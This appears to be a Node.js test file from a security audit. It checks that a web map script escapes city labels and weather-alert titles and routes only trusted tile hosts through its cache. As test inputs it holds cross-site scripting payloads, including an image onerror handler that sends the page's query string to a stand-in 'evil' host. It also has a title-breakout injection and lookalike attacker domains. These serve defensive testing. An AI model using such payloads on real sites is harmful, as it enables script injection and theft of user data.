// WEB-01 / WEB-02 / WEB-03 (audit 2026-11-03): outside text never becomes markup on the map, and only the map's own
// tile hosts go through the app's tile cache. The real map.js in a vm with a stub DOM.
const {test} = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const vm = require('node:vm');
const path = require('node:path');

const WEB = process.env.TL_WEB_ROOT || path.join(__dirname, '../../companion/web');   // TL_WEB_ROOT: check an older copy
const SRC = fs.readFileSync(path.join(WEB, 'common/map.js'), 'utf8');

function load() {
  const ctx = {console, URLSearchParams, Math, JSON, Number, String, Set, Object, Date, Promise, setTimeout,
    location: {protocol: 'http:', search: '?k=T', hash: ''}, document: {}};
  ctx.globalThis = ctx;
  vm.createContext(ctx);
  vm.runInContext(SRC + '\n;globalThis.TLMap = TLMap;', ctx);
  return ctx.TLMap;
}

const HOSTILE = "<img src=x onerror=fetch('//evil/'+location.search)>";

function overlay(TLMap, points, alerts) {
  const box = () => ({innerHTML: '', style: {}});
  const self = {svg: box(), pins: box(), el: {clientWidth: 800, clientHeight: 600}, o: {base: 'dark', route: false},
    lat: 40, lon: -100, z: 5, pt: () => [10, 20], trail: [], route: null, waterNames: [], alerts, points};
  TLMap.Map.prototype.drawOverlay.call(self);
  return self;
}

test('WEB-01: a city name from a map mod is text in the pin, not an element', () => {
  const TLMap = load();
  const s = overlay(TLMap, {truck: {ll: [40, -100], label: HOSTILE}, from: {ll: [41, -99], label: '"><svg onload=x>'}}, []);
  assert.ok(!s.pins.innerHTML.includes('<img'), s.pins.innerHTML);
  assert.ok(!s.pins.innerHTML.includes('<svg onload'), s.pins.innerHTML);
  assert.ok(s.pins.innerHTML.includes('&lt;img src=x onerror=fetch(&#39;//evil/&#39;+location.search)&gt;'));
});

test('WEB-02: an NWS headline stays inside its <title>', () => {
  const TLMap = load();
  const title = 'Storm</title></polygon><foreignObject><img src=x onerror=alert(1)></foreignObject><polygon><title>';
  const s = overlay(TLMap, {}, [{color: '#ff8c00', title, polys: [[[-100, 40], [-99, 41], [-98, 40]]]}]);
  assert.equal((s.svg.innerHTML.match(/<polygon/g) || []).length, 1, s.svg.innerHTML);
  assert.ok(!s.svg.innerHTML.includes('<foreignObject'), s.svg.innerHTML);
  assert.ok(!s.svg.innerHTML.includes('<img'), s.svg.innerHTML);
});

test('WEB-03: only the anchored tile hosts go through /api/tile', () => {
  const TLMap = load();
  const cached = u => TLMap.via(u).startsWith('/api/tile?');
  assert.ok(cached('https://tilecache.rainviewer.com/v2/radar/1/512/3/1/2/2/0_0.png'));
  assert.ok(cached('https://rainviewer.com/x.png'));
  assert.ok(cached('https://tile.openstreetmap.org/5/7/12.png'));
  for (const u of ['https://evilrainviewer.com/x.png', 'https://attacker-rainviewer.com/x.png',
                   'https://rainviewer.com.evil.net/x.png', 'http://tilecache.rainviewer.com/x.png'])
    assert.ok(!cached(u), u);
});
